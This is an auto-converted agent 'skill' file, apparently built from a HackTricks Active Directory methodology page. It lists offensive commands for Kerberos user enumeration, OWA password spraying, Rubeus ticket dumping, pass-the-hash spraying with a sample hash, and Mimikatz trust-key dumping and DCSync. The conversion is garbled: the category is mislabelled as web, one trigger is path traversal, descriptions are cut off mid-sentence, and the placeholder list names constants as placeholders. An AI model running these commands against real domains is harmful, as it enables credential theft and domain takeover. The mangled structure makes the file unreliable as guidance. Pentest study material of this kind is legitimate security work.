---
id: challenge-active-directory-methodology-1f4d37
name: Active Directory Methodology
description: Active Directory serves as a foundational technology, enabling network administrators to efficiently create and manage domains, users, and objects within a network. It is engineered to scale, facilitating the organization of an extensive number of users into manageable groups and subgroups, while controlling access rights at various levels. The structure of Active Directory is comprised of three primary layers: domains, trees, and forests. A domain encompasses a collection of objects, such as users or devices, sharing a common database. Trees are groups of these domains linked by a shared stru
category: web
triggers: [active directory methodology, path_traversal, unknown, active, directory, methodology]
tools: [nmap, gobuster, netcat, file, smbclient, responder]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-5fd6f032ee50
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, bloodhound]
---
# Active Directory Methodology

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-5fd6f032ee50.json` (`TECH-0210BD56E7AC37CF`)
**Source validation:** `imported`

## When to use

- Active Directory Methodology
- path_traversal
- Unknown

## Steps

### 1. User enumeration

Anonymous SMB/LDAP enum: Check the pentesting SMB and pentesting LDAP pages. Kerbrute enum: When an invalid username is requested the server will respond using the Kerberos error code _KRB5KDC\_ERR\_C\_PRINCIPAL\_UNKNOWN_, allowing us to determine that the username was invalid. Valid usernames will illicit either the TGT in a AS-REP response or the error _KRB5KDC\_ERR\_PREAUTH\_REQUIRED_, indicating that the user is required to perform pre-authentication. OWA (Outlook Web Access) Server If you f

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc {target_ip} usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" 
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='',userdb=/root/Desktop/usernames.txt 

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
```

### 2. User enumeration (command 2)

Anonymous SMB/LDAP enum: Check the pentesting SMB and pentesting LDAP pages. Kerbrute enum: When an invalid username is requested the server will respond using the Kerberos error code _KRB5KDC\_ERR\_C\_PRINCIPAL\_UNKNOWN_, allowing us to determine that the username was invalid. Valid usernames will illicit either the TGT in a AS-REP response or the error _KRB5KDC\_ERR\_PREAUTH\_REQUIRED_, indicating that the user is required to perform pre-authentication. OWA (Outlook Web Access) Server If you f

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

### 3. Current Session Tickets

It's very unlikely that you will find tickets in the current user giving you permission to access unexpected resources, but you could check:

**Expected:** ## List all tickets (if not admin, only current user tickets) .\Rubeus.exe triage ## Dump the interesting one by luid .\Rubeus.exe dump /service:krbtgt /luid: /nowrap [IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String(""))

### 4. Credentials Reuse

If you have the hash or password of a local administrator you should try to login locally to other PCs with it. {% hint style="warning" %} Note that this is quite noisy and LAPS would mitigate it. {% endhint %}

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth {target_ip}/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

### 5. Child-to-Parent forest privilege escalation

{% hint style="warning" %} There are 2 trusted keys, one for _Child --> Parent_ and another one for _Parent_ --> _Child_.\ You can the one used by the current domain them with: Documented artifact: Get-DomainTrust SourceName : sub.domain.local --> current domain TargetName : domain.local --> foreign domain TrustType : WINDOWS_ACTIVE_DIRECTORY TrustAttributes : WITHIN_FOREST --> WITHIN_FOREST: Both in the same forest TrustDirection : Bidirectional --> Trust direction (2ways in this case) WhenCreated : 2/19/2021 1:28:00 PM WhenChanged : 2/19/2021 1:28:00 PM

### 6. Child-to-Parent forest privilege escalation (command 2)

{% hint style="warning" %} There are 2 trusted keys, one for _Child --> Parent_ and another one for _Parent_ --> _Child_.\ You can the one used by the current domain them with:

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
```

### 7. External Forest Domain - One-Way (Inbound) or bidirectional

In this scenario your domain is trusted by an external one giving you undetermined permissions over it. You will need to find which principals of your domain have which access over the external domain and then try to exploit it: {% content-ref url="external-forest-domain-oneway-inbound.md" %} external-forest-domain-oneway-inbound.md {% endcontent-ref %}

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

### 8. External Forest Domain - One-Way (Outbound)

In this scenario your domain is trusting some privileges to principal from a different domains. However, when a domain is trusted by the trusting domain, the trusted domain creates a user with a predictable name that uses as password the trusted password. Which means that it's possible to access a user from the trusting domain to get inside the trusted one to enumerate it and try to escalate more privileges: {% content-ref url="external-forest-domain-one-way-outbound.md" %} external-forest-domai

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

## Placeholders to review

`WINDOWS`, `ACTIVE_DIRECTORY`, `WINDOWS_ACTIVE_DIRECTORY`, `FOREST_TRANSITIVE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
